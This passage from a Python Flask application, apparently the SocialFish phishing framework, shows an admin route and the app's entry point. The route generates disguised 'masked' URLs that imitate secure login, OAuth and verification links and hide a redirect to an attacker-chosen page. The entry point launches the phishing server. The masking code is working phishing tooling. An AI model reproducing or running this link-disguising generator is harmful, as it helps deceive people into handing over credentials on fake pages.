            rand_num = random.randint(1000, 9999)
            rand_hex = hashlib.md5(f"{original_url}{i}".encode()).hexdigest()[:8]
            
            patterns = [
                f"https://{sub}-{rand_num}.{domain}/auth?session={keyword}&return={encoded_url}",
                f"https://{domain}/{keyword}/verify?sid={rand_hex}&redirect={encoded_url}",
                f"https://secure.{domain}/login?ref={keyword}&dest={encoded_url}",
                f"https://accounts.{domain}/signin?continue={encoded_url}&source=mobile",
                f"https://{sub}.{domain}/oauth?client_id={keyword}&redirect_uri={encoded_url}",
                f"https://{domain}/api/auth?token={rand_hex}{rand_num}&next={encoded_url}",
                f"https://mobile.{domain}/{keyword}?session_id={rand_hex}&target={encoded_url}",
                f"https://online.{domain}/secure/login?ref={keyword}&return_url={encoded_url}",
            ]
            masked_urls.append(random.choice(patterns))
        
        # Remove duplicates
        masked_urls = list(dict.fromkeys(masked_urls))
        
        logger.info(f"Generated {len(masked_urls)} masked URLs (shell-style)")
        return render_template('admin/advanced_tools.html', masked_urls_shell=masked_urls[:10])
    except Exception as e:
        logger.error(f"Error generating masked URLs (shell): {e}")
        flash(f'Error: {str(e)}', 'error')
        return redirect('/admin/advanced-tools')

#--------------------------------------------------------------------------------------------------------------------------------
# Main function

def main():
    """Initialize and run the application"""
    if version_info < (3, 0, 0):
        print('[!] Please use Python 3. $ python3 SocialFish.py')
        exit(0)
    
    logger.info("Starting SocialFish v3.1")
    head()
    cleanFake()
    
    # Initialize database
    initDB(DATABASE)
    logger.info(f"Database initialized: {DATABASE}")
    
    # Run application
    if FLASK_ENV == 'production' and not FLASK_DEBUG:
        logger.info(f"Running in production mode on {HOST}:{PORT}")
        logger.warning("For production, use: gunicorn -w 4 -b 0.0.0.0:5000 SocialFish:app")
    else:
        logger.warning("Running in development mode - DO NOT use in production!")
    
    app.run(host=HOST, port=PORT, debug=FLASK_DEBUG)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        logger.info("Application stopped by user")
        exit(0)
    except Exception as e:
        logger.critical(f"Fatal error: {e}")
        exit(1)
